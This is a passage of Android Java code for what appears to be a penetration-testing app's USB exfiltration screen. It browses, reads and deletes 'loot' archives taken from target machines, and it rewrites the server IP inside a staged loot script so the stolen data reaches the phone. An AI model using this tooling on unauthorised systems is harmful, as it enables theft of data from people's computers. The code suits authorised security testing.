                        archives.add(new LootArchive(file));
                    }
                }
            }
        }
        Collections.sort(archives, (a, b) -> Long.compare(b.getTimestamp(), a.getTimestamp()));
        return archives;
    }

    private void confirmDeleteArchive(LootArchive archive, List<LootArchive> archives,
                                      LootArchiveAdapter adapter, UsbLootViewerDialogBinding sheet) {
        if (!isAdded()) return;
        new MaterialAlertDialogBuilder(requireContext(), R.style.DialogStyleCompat)
                .setTitle(R.string.nh_exfil_loot_delete_title)
                .setMessage(getString(R.string.nh_exfil_loot_delete_message, archive.getFilename()))
                .setPositiveButton(R.string.delete, (dialog, which) -> deleteArchive(archive, archives, adapter, sheet))
                .setNegativeButton(R.string.cancel, null)
                .show();
    }

    private void deleteArchive(LootArchive archive, List<LootArchive> archives,
                               LootArchiveAdapter adapter, UsbLootViewerDialogBinding sheet) {
        OPS.execute(() -> {
            CommandResult result = RootCommand.runSync(QUICK_TIMEOUT_S,
                    "rm -f " + OwnedProcess.quote(archive.getFile().getAbsolutePath()));
            mainHandler.post(() -> {
                if (!isAdded()) return;
                if (!result.isSuccess()) {
                    appendLog(result.describeFailure());
                    NhPaths.showMessage(requireContext(), getString(R.string.nh_exfil_loot_delete_failed));
                    return;
                }
                appendLog(getString(R.string.nh_exfil_log_loot_deleted, archive.getFilename()));
                archives.remove(archive);
                adapter.notifyDataSetChanged();
                boolean empty = archives.isEmpty();
                sheet.rvLootArchives.setVisibility(empty ? View.GONE : View.VISIBLE);
                sheet.lootEmpty.setVisibility(empty ? View.VISIBLE : View.GONE);
            });
        });
    }

    private void viewArchiveContents(LootArchive archive) {
        OPS.execute(() -> {
            Context context = appContext();
            if (context == null) return;
            String filename = archive.getFilename();
            String path = OwnedProcess.quote(archive.getFile().getAbsolutePath());
            boolean isZip;
            String listCmd;
            if (filename.endsWith(".tar.gz")) {
                listCmd = "tar -tzf " + path;
                isZip = false;
            } else if (filename.endsWith(".zip")) {
                listCmd = "unzip -l " + path;
                isZip = true;
            } else {
                appendLog(context.getString(R.string.nh_exfil_archive_unsupported) + ": " + filename);
                mainHandler.post(() -> {
                    if (isAdded()) {
                        NhPaths.showMessage(requireContext(), getString(R.string.nh_exfil_archive_unsupported));
                    }
                });
                return;
            }
            CommandResult result = RootCommand.runSync(QUICK_TIMEOUT_S, listCmd);
            if (!result.isSuccess() || result.stdout.trim().isEmpty()) {
                appendLog(result.describeFailure());
                mainHandler.post(() -> {
                    if (isAdded()) {
                        NhPaths.showMessage(requireContext(), getString(R.string.nh_exfil_archive_read_failed));
                    }
                });
                return;
            }
            final String[] files = isZip ? parseZipListing(result.stdout) : result.stdout.split("\n");
            mainHandler.post(() -> showArchiveFilesDialog(archive, files));
        });
    }

    /** unzip -l listing: keep only the filename column between the ---- rules. */
    private static String[] parseZipListing(String listing) {
        List<String> fileNames = new ArrayList<>();
        boolean inFileSection = false;
        for (String line : listing.split("\n")) {
            if (line.contains("----")) {
                if (!inFileSection) {
                    inFileSection = true;
                } else {
                    break;
                }
                continue;
            }
            if (inFileSection && !line.trim().isEmpty()) {
                String[] parts = line.trim().split("\\s+");
                if (parts.length >= 4) {
                    fileNames.add(parts[parts.length - 1]);
                }
            }
        }
        return fileNames.toArray(new String[0]);
    }

    private void showArchiveFilesDialog(LootArchive archive, String[] files) {
        if (binding == null || !isAdded()) return;
        Context context = requireContext();
        UsbArchiveContentsDialogBinding sheet = UsbArchiveContentsDialogBinding.inflate(getLayoutInflater());
        sheet.tvArchiveTitle.setText(getString(R.string.nh_exfil_archive_title, archive.getFilename()));
        sheet.tvArchiveInfo.setText(getString(R.string.nh_exfil_archive_info, files.length,
                archive.getFormattedSize()));
        sheet.rvArchiveFiles.setLayoutManager(new LinearLayoutManager(context));
        sheet.rvArchiveFiles.setAdapter(new ArchiveFilesAdapter(archive, files));
        boolean empty = files.length == 0;
        sheet.rvArchiveFiles.setVisibility(empty ? View.GONE : View.VISIBLE);
        sheet.archiveEmpty.setVisibility(empty ? View.VISIBLE : View.GONE);
        BottomSheetDialog dialog = new BottomSheetDialog(context);
        dialog.setContentView(sheet.getRoot());
        sheet.btnCloseArchiveViewer.setOnClickListener(v -> dialog.dismiss());
        dialog.show();
    }

    private class ArchiveFilesAdapter extends RecyclerView.Adapter<ArchiveFilesAdapter.Row> {
        private final LootArchive archive;
        private final String[] files;

        ArchiveFilesAdapter(LootArchive archive, String[] files) {
            this.archive = archive;
            this.files = files;
        }

        @NonNull
        @Override
        public Row onCreateViewHolder(@NonNull ViewGroup parent, int viewType) {
            return new Row(UsbArchiveFileItemBinding.inflate(
                    LayoutInflater.from(parent.getContext()), parent, false));
        }

        @Override
        public void onBindViewHolder(@NonNull Row holder, int position) {
            final String filename = files[position];
            holder.binding.tvFileName.setText(filename);
            holder.binding.tvFileSize.setText(getString(filename.endsWith("/")
                    ? R.string.nh_exfil_archive_entry_dir
                    : R.string.nh_exfil_archive_entry_file));
            if (!filename.endsWith("/") && isTextFile(filename)) {
                holder.binding.getRoot().setOnClickListener(v -> viewFileContents(archive, filename));
            } else {
                holder.binding.getRoot().setOnClickListener(null);
                holder.binding.getRoot().setClickable(false);
            }
        }

        @Override
        public int getItemCount() {
            return files.length;
        }

        class Row extends RecyclerView.ViewHolder {
            final UsbArchiveFileItemBinding binding;

            Row(UsbArchiveFileItemBinding binding) {
                super(binding.getRoot());
                this.binding = binding;
            }
        }
    }

    private static boolean isTextFile(String filename) {
        return filename.endsWith(".txt") || filename.endsWith(".log")
                || filename.endsWith(".conf") || filename.endsWith(".sh")
                || filename.endsWith(".py") || filename.endsWith(".xml")
                || filename.endsWith(".json") || filename.endsWith(".ini");
    }

    private void viewFileContents(LootArchive archive, String filename) {
        OPS.execute(() -> {
            Context context = appContext();
            if (context == null) return;
            String path = OwnedProcess.quote(archive.getFile().getAbsolutePath());
            String extractCmd = archive.getFilename().endsWith(".tar.gz")
                    ? "tar -xzf " + path + " -O " + OwnedProcess.quote(filename)
                    : "unzip -p " + path + " " + OwnedProcess.quote(filename);
            CommandResult result = RootCommand.runSync(QUICK_TIMEOUT_S, extractCmd);
            if (!result.isSuccess()) {
                appendLog(result.describeFailure());
                mainHandler.post(() -> {
                    if (isAdded()) {
                        NhPaths.showMessage(requireContext(), getString(R.string.nh_exfil_archive_read_failed));
                    }
                });
                return;
            }
            String content = result.stdout;
            boolean truncated = false;
            if (content.length() > FILE_VIEW_CHAR_LIMIT) {
                content = content.substring(0, FILE_VIEW_CHAR_LIMIT);
                truncated = true;
            }
            final String shown = truncated
                    ? content + "\n\n" + context.getString(R.string.nh_exfil_file_view_truncated, FILE_VIEW_CHAR_LIMIT)
                    : content;
            mainHandler.post(() -> {
                if (isAdded()) {
                    showFileContentDialog(filename, shown);
                }
            });
        });
    }

    private void showFileContentDialog(String filename, String content) {
        TextView textView = new TextView(requireContext());
        TextViewCompat.setTextAppearance(textView, R.style.Tech_Text_Mono);
        textView.setText(content);
        textView.setTextIsSelectable(true);
        int pad = (int) getResources().getDimension(R.dimen.system_space_md);
        textView.setPadding(pad, pad, pad, pad);
        ScrollView scrollView = new ScrollView(requireContext());
        scrollView.addView(textView);

        new MaterialAlertDialogBuilder(requireContext(), R.style.DialogStyleCompat)
                .setTitle(filename)
                .setView(scrollView)
                .setPositiveButton(R.string.nh_exfil_loot_close, null)
                .show();
    }

    // ---------- Helpers ----------

    private void showInfoDialog() {
        new MaterialAlertDialogBuilder(requireContext(), R.style.DialogStyleCompat)
                .setTitle(R.string.info)
                .setMessage(R.string.usb_exfil_description)
                .setPositiveButton(android.R.string.ok, null)
                .show();
    }

    @Nullable
    private Context appContext() {
        Context context = getActivity();
        return context == null ? null : context.getApplicationContext();
    }

    /** "IP_GW: <ip>" is what the usbtethering script logs for the RNDIS gateway. */
    private String extractGatewayIpFromLogs() {
        try {
            CommandResult result = RootCommand.runSync(QUICK_TIMEOUT_S,
                    "grep 'IP_GW:' " + LOG_FILE + " | tail -1 | awk '{print $2}'");
            String ip = result.stdout.trim();
            if (result.isSuccess() && ip.matches("\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}")) {
                return ip;
            }
        } catch (RuntimeException e) {
            // fall through to the caller's default
        }
        return null;
    }

    /** Rewrites hardcoded server IPs in the staged loot script to the detected one. */
    private void injectIpIntoScript(String scriptPath, String rndisIp) {
        Context context = appContext();
        if (context == null) return;
        try {
            File scriptFile = new File(scriptPath);
            if (!scriptFile.exists()) {
                appendLog(context.getString(R.string.nh_exfil_log_script_missing, scriptPath));
                return;
            }
            StringBuilder content = new StringBuilder();
            try (BufferedReader reader = new BufferedReader(new FileReader(scriptFile))) {
                String line;
                while ((line = reader.readLine()) != null) {
                    content.append(line).append("\n");
                }
            }
            String scriptContent = content.toString()
                    .replaceAll("192\\.168\\.137\\.1", rndisIp)
                    .replaceAll("SERVER_IP=\"[^\"]*\"", "SERVER_IP=\"" + rndisIp + "\"")
                    .replaceAll("\\$SERVER_IP = \"[^\"]*\"", "\\$SERVER_IP = \"" + rndisIp + "\"");
            try (FileWriter writer = new FileWriter(scriptFile)) {
                writer.write(scriptContent);
            }
            appendLog(context.getString(R.string.nh_exfil_log_ip_injected, rndisIp));
        } catch (IOException e) {
            appendLog(context.getString(R.string.nh_exfil_log_ip_error, String.valueOf(e.getMessage())));
        }
    }
}
